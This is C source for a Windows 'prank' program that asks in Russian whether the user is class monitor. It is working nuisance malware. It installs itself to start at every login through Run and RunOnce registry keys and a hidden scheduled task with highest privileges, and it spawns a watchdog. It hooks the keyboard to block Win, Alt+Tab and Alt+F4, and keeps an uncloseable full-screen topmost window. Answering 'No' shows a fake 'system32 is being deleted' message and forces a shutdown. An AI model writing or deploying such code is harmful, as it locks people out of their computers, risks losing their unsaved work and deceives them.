#include "Quest.h"
#include "Watchdog.h"

#define ID_BTN_YES 101
#define ID_BTN_NO  102
#define TIMER_SHUTDOWN 1

const char* MUTEX_MAIN = "Global\\StarostaPrank_Main";

static int    g_mode = 0;
static HWND   g_hBtnYes = NULL;
static HWND   g_hBtnNo = NULL;
static bool   g_shouldDeleteSelf = false;

static HFONT  g_hFontBtn = NULL;
static HFONT  g_hFontTitle = NULL;
static HFONT  g_hFontPrank = NULL;
static HHOOK  g_hKbHook = NULL;
static HANDLE g_hMainMutex = NULL;

static const char* RUN_KEY_PATH = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
static const char* RUNONCE_KEY_PATH = "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce";
static const char* VALUE_NAME = "StarostaPrank";
static const char* TASK_NAME = "StarostaPrankTask";

// ============================================================
//  Маркер «не перезапускать»
// ============================================================
static void GetStopMarkerPath(char* outPath, size_t size) {
    char tmp[MAX_PATH] = {};
    GetTempPathA(MAX_PATH, tmp);
    snprintf(outPath, size, "%sStarostaPrank_Stop.marker", tmp);
}
static void CreateStopMarker() {
    char markerPath[MAX_PATH] = {};
    GetStopMarkerPath(markerPath, sizeof(markerPath));
    HANDLE h = CreateFileA(markerPath, GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h != INVALID_HANDLE_VALUE) CloseHandle(h);
}
static void DeleteStopMarker() {
    char markerPath[MAX_PATH] = {};
    GetStopMarkerPath(markerPath, sizeof(markerPath));
    DeleteFileA(markerPath);
}

// ============================================================
//  Автозагрузка через HKCU\...\Run
// ============================================================
void SetAutoStart(bool enable) {
    HKEY hKey = NULL;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, RUN_KEY_PATH, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        if (enable) {
            char exePath[MAX_PATH] = {};
            GetModuleFileNameA(NULL, exePath, MAX_PATH);
            char quotedPath[MAX_PATH + 4] = {};
            snprintf(quotedPath, sizeof(quotedPath), "\"%s\"", exePath);
            RegSetValueExA(hKey, VALUE_NAME, 0, REG_SZ,
                (const BYTE*)quotedPath, (DWORD)strlen(quotedPath) + 1);
        }
        else {
            RegDeleteValueA(hKey, VALUE_NAME);
        }
        RegCloseKey(hKey);
    }
}

// ============================================================
//  RunOnce — гарантирует ОДИН перезапуск после входа в систему
// ============================================================
void SetRunOnce(bool enable) {
    HKEY hKey = NULL;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, RUNONCE_KEY_PATH, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        if (enable) {
            char exePath[MAX_PATH] = {};
            GetModuleFileNameA(NULL, exePath, MAX_PATH);
            char quotedPath[MAX_PATH + 4] = {};
            snprintf(quotedPath, sizeof(quotedPath), "\"%s\"", exePath);
            RegSetValueExA(hKey, VALUE_NAME, 0, REG_SZ,
                (const BYTE*)quotedPath, (DWORD)strlen(quotedPath) + 1);
        }
        else {
            RegDeleteValueA(hKey, VALUE_NAME);
        }
        RegCloseKey(hKey);
    }
}

// ============================================================
//  Задача в Планировщике (schtasks)
//  Триггер: ONLOGON. Действие: запуск exe.
// ============================================================
void SetScheduledTask(bool enable) {
    char exePath[MAX_PATH] = {};
    GetModuleFileNameA(NULL, exePath, MAX_PATH);

    char cmd[MAX_PATH * 3] = {};
    if (enable) {
        // /RU "%USERNAME%" — задача от текущего пользователя, без запроса пароля
        // /SC ONLOGON — при входе в систему
        // /RL HIGHEST  — наивысшие права
        // /F           — перезаписать, если уже есть
        snprintf(cmd, sizeof(cmd),
            "schtasks /Create /TN \"%s\" /TR \"\\\"%s\\\"\" /SC ONLOGON /RL HIGHEST /F",
            TASK_NAME, exePath);
    }
    else {
        snprintf(cmd, sizeof(cmd),
            "schtasks /Delete /TN \"%s\" /F", TASK_NAME);
    }

    STARTUPINFOA si = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION pi = {};
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE,
        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        // Ждём завершения schtasks — иначе удаление задачи может произойти
        // после выхода из программы и не успеть
        WaitForSingleObject(pi.hProcess, 10000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
}

// ============================================================
//  Полная очистка всех механизмов
// ============================================================
void RemoveAllPersistence() {
    SetAutoStart(false);
    SetRunOnce(false);
    SetScheduledTask(false);
    RegDeleteKeyA(HKEY_CURRENT_USER, "Software\\StarostaPrank"); // от старых версий
}

// ============================================================
//  Самоудаление / shutdown
// ============================================================
void CleanupAndScheduleSelfDelete() {
    RemoveAllPersistence();
    g_shouldDeleteSelf = true;
    CreateStopMarker();
}

void ExecuteSelfDelete() {
    char exePath[MAX_PATH] = {};
    GetModuleFileNameA(NULL, exePath, MAX_PATH);

    char cmd[MAX_PATH * 2] = {};
    snprintf(cmd, sizeof(cmd),
        "cmd.exe /c ping 127.0.0.1 -n 3 > nul & del /f /q \"%s\"", exePath);

    STARTUPINFOA si = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION pi = {};
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE,
        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
}

void ScheduleShutdown() {
    system("shutdown /s /f /t 5");
}

void AbortShutdown() {
    system("shutdown /a");
}

// ============================================================
//  Низкоуровневый хук клавиатуры
// ============================================================
LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) {
        KBDLLHOOKSTRUCT* kb = (KBDLLHOOKSTRUCT*)lParam;
        bool isDown = (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN);
        if (!isDown) return CallNextHookEx(g_hKbHook, nCode, wParam, lParam);

        if (kb->vkCode == VK_LWIN || kb->vkCode == VK_RWIN)
            return 1;

        if (GetAsyncKeyState(VK_MENU) & 0x8000) {
            if (kb->vkCode == VK_TAB || kb->vkCode == VK_ESCAPE || kb->vkCode == VK_F4)
                return 1;
        }

        if ((GetAsyncKeyState(VK_CONTROL) & 0x8000) && kb->vkCode == VK_ESCAPE)
            return 1;

        if ((GetAsyncKeyState(VK_LWIN) & 0x8000) ||
            (GetAsyncKeyState(VK_RWIN) & 0x8000)) {
            switch (kb->vkCode) {
            case 'D': case 'M': case 'R': case 'E': case 'L':
                return 1;
            }
        }
    }
    return CallNextHookEx(g_hKbHook, nCode, wParam, lParam);
}

// ============================================================
//  WndProc
// ============================================================
LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {

    case WM_CREATE: {
        g_hFontBtn = CreateFontA(
            36, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
            DEFAULT_CHARSET, OUT_OUTLINE_PRECIS, CLIP_DEFAULT_PRECIS,
            CLEARTYPE_QUALITY, VARIABLE_PITCH, "Segoe UI");

        g_hBtnYes = CreateWindowExA(
            0, "BUTTON", "Да",
            WS_TABSTOP | WS_VISIBLE | WS_CHILD | BS_PUSHBUTTON,
            0, 0, 220, 80, hwnd, (HMENU)ID_BTN_YES,
            ((LPCREATESTRUCT)lParam)->hInstance, NULL);

        g_hBtnNo = CreateWindowExA(
            0, "BUTTON", "Нет",
            WS_TABSTOP | WS_VISIBLE | WS_CHILD | BS_PUSHBUTTON,
            0, 0, 220, 80, hwnd, (HMENU)ID_BTN_NO,
            ((LPCREATESTRUCT)lParam)->hInstance, NULL);

        SendMessageA(g_hBtnYes, WM_SETFONT, (WPARAM)g_hFontBtn, TRUE);
        SendMessageA(g_hBtnNo, WM_SETFONT, (WPARAM)g_hFontBtn, TRUE);

        ShutdownBlockReasonCreate(hwnd, L"Программа ещё работает");

        g_hMainMutex = CreateMutexA(NULL, FALSE, MUTEX_MAIN);
        SpawnWatchdog();

        g_hKbHook = SetWindowsHookExA(WH_KEYBOARD_LL, LowLevelKeyboardProc,
            GetModuleHandleA(NULL), 0);
        break;
    }

    case WM_SIZE: {
        int width = LOWORD(lParam);
        int height = HIWORD(lParam);
        int btnW = 220, btnH = 80, gap = 40;
        int cx = width / 2;
        int cy = height / 2 + 60;
        MoveWindow(g_hBtnYes, cx - btnW - gap / 2, cy, btnW, btnH, TRUE);
        MoveWindow(g_hBtnNo, cx + gap / 2, cy, btnW, btnH, TRUE);
        break;
    }

    case WM_COMMAND: {
        if (HIWORD(wParam) != BN_CLICKED) break;
        if (g_mode != 0) break;

        if (LOWORD(wParam) == ID_BTN_YES) {
            CleanupAndScheduleSelfDelete();

            MessageBoxExA(NULL, "Отлично, мы запомним", "Информация",
                MB_OK | MB_ICONINFORMATION | MB_TOPMOST | MB_SETFOREGROUND | MB_TASKMODAL,
                0);

            DestroyWindow(hwnd);
        }
        else if (LOWORD(wParam) == ID_BTN_NO) {
            g_mode = 1;
            ShowWindow(g_hBtnYes, SW_HIDE);
            ShowWindow(g_hBtnNo, SW_HIDE);
            InvalidateRect(hwnd, NULL, TRUE);
            UpdateWindow(hwnd);

            ScheduleShutdown();
        }
        break;
    }

    case WM_TIMER: {
        if (wParam == TIMER_SHUTDOWN && g_mode == 1) ScheduleShutdown();
        break;
    }

    case WM_ACTIVATEAPP: {
        if (!wParam) {
            SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, 0, 0,
                SWP_NOMOVE | SWP_NOSIZE | SWP_SHOWWINDOW);
            SetForegroundWindow(hwnd);
            BringWindowToTop(hwnd);
        }
        break;
    }

    case WM_WINDOWPOSCHANGING: {
        WINDOWPOS* wp = (WINDOWPOS*)lParam;
        wp->hwndInsertAfter = HWND_TOPMOST;
        wp->flags &= ~(SWP_HIDEWINDOW);
        break;
    }

    case WM_SIZING: {
        RECT* r = (RECT*)lParam;
        r->left = 0; r->top = 0;
        r->right = GetSystemMetrics(SM_CXSCREEN);
        r->bottom = GetSystemMetrics(SM_CYSCREEN);
        return TRUE;
    }

    case WM_MOVING: {
        RECT* r = (RECT*)lParam;
        r->left = 0; r->top = 0;
        r->right = GetSystemMetrics(SM_CXSCREEN);
        r->bottom = GetSystemMetrics(SM_CYSCREEN);
        return TRUE;
    }

    case WM_KILLFOCUS: {
        SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, 0, 0,
            SWP_NOMOVE | SWP_NOSIZE | SWP_NOACTIVATE);
        SetForegroundWindow(hwnd);
        break;
    }

    case WM_SYSCOMMAND: {
        switch (wParam & 0xFFF0) {
        case SC_CLOSE: case SC_MINIMIZE: case SC_MAXIMIZE:
        case SC_RESTORE: case SC_MOVE: case SC_SIZE:
        case SC_MONITORPOWER: case SC_SCREENSAVE:
            return 0;
        }
        break;
    }

    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hwnd, &ps);

        RECT rect; GetClientRect(hwnd, &rect);
        HBRUSH hBrush = CreateSolidBrush(g_mode == 0 ? RGB(24, 28, 36)
            : RGB(15, 15, 15));
        FillRect(hdc, &rect, hBrush);
        DeleteObject(hBrush);
        SetBkMode(hdc, TRANSPARENT);

        if (g_mode == 0) {
            if (!g_hFontTitle) g_hFontTitle = CreateFontA(
                64, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
                DEFAULT_CHARSET, OUT_OUTLINE_PRECIS, CLIP_DEFAULT_PRECIS,
                CLEARTYPE_QUALITY, VARIABLE_PITCH, "Segoe UI");
            HFONT old = (HFONT)SelectObject(hdc, g_hFontTitle);
            SetTextColor(hdc, RGB(255, 255, 255));
            RECT tr = rect; tr.bottom = rect.bottom / 2 + 10;
            DrawTextA(hdc, "Ты староста?", -1, &tr,
                DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            SelectObject(hdc, old);
        }
        else {
            if (!g_hFontPrank) g_hFontPrank = CreateFontA(
                52, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
                DEFAULT_CHARSET, OUT_OUTLINE_PRECIS, CLIP_DEFAULT_PRECIS,
                CLEARTYPE_QUALITY, VARIABLE_PITCH, "Segoe UI");
            HFONT old = (HFONT)SelectObject(hdc, g_hFontPrank);
            SetTextColor(hdc, RGB(235, 64, 52));
            DrawTextA(hdc, "Печально, папка system32 удаляется...", -1, &rect,
                DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            SelectObject(hdc, old);
        }

        EndPaint(hwnd, &ps);
        break;
    }

    case WM_CLOSE:
        return 0;

    case WM_DESTROY: {
        KillTimer(hwnd, TIMER_SHUTDOWN);
        ShutdownBlockReasonDestroy(hwnd);

        if (g_hKbHook) { UnhookWindowsHookEx(g_hKbHook); g_hKbHook = NULL; }
        if (g_hFontBtn) { DeleteObject(g_hFontBtn);   g_hFontBtn = NULL; }
        if (g_hFontTitle) { DeleteObject(g_hFontTitle); g_hFontTitle = NULL; }
        if (g_hFontPrank) { DeleteObject(g_hFontPrank); g_hFontPrank = NULL; }

        PostQuitMessage(0);
        break;
    }

    default:
        return DefWindowProcA(hwnd, msg, wParam, lParam);
    }
    return 0;
}

// ============================================================
//  WinMain
// ============================================================
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance,
    LPSTR lpCmdLine, int nCmdShow) {
    (void)hPrevInstance;
    (void)nCmdShow;

    if (lpCmdLine && strstr(lpCmdLine, "--watchdog")) {
        return RunWatchdog();
    }

    DeleteStopMarker();

    HANDLE hExisting = OpenMutexA(SYNCHRONIZE, FALSE, MUTEX_MAIN);
    if (hExisting) { CloseHandle(hExisting); return 0; }

    // === Все механизмы автозапуска ===
    SetAutoStart(true);       // HKCU\...\Run
    SetRunOnce(true);         // HKCU\...\RunOnce (одноразовый перезапуск)
    SetScheduledTask(true);   // schtasks ONLOGON (видна только в Планировщике)

    const char* CLASS_NAME = "StarostaPrankWindow";

    WNDCLASSA wc = {};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInstance;
    wc.lpszClassName = CLASS_NAME;
    wc.hCursor = LoadCursor(NULL, IDC_ARROW);

    RegisterClassA(&wc);

    HWND hwnd = CreateWindowExA(
        WS_EX_TOPMOST, CLASS_NAME, "Проверка",
        WS_POPUP | WS_VISIBLE,
        0, 0,
        GetSystemMetrics(SM_CXSCREEN),
        GetSystemMetrics(SM_CYSCREEN),
        NULL, NULL, hInstance, NULL);

    if (!hwnd) return 0;

    MSG msg = {};
    while (GetMessageA(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageA(&msg);
    }

    if (g_shouldDeleteSelf) ExecuteSelfDelete();

    if (g_hMainMutex) { CloseHandle(g_hMainMutex); g_hMainMutex = NULL; }

    return 0;
}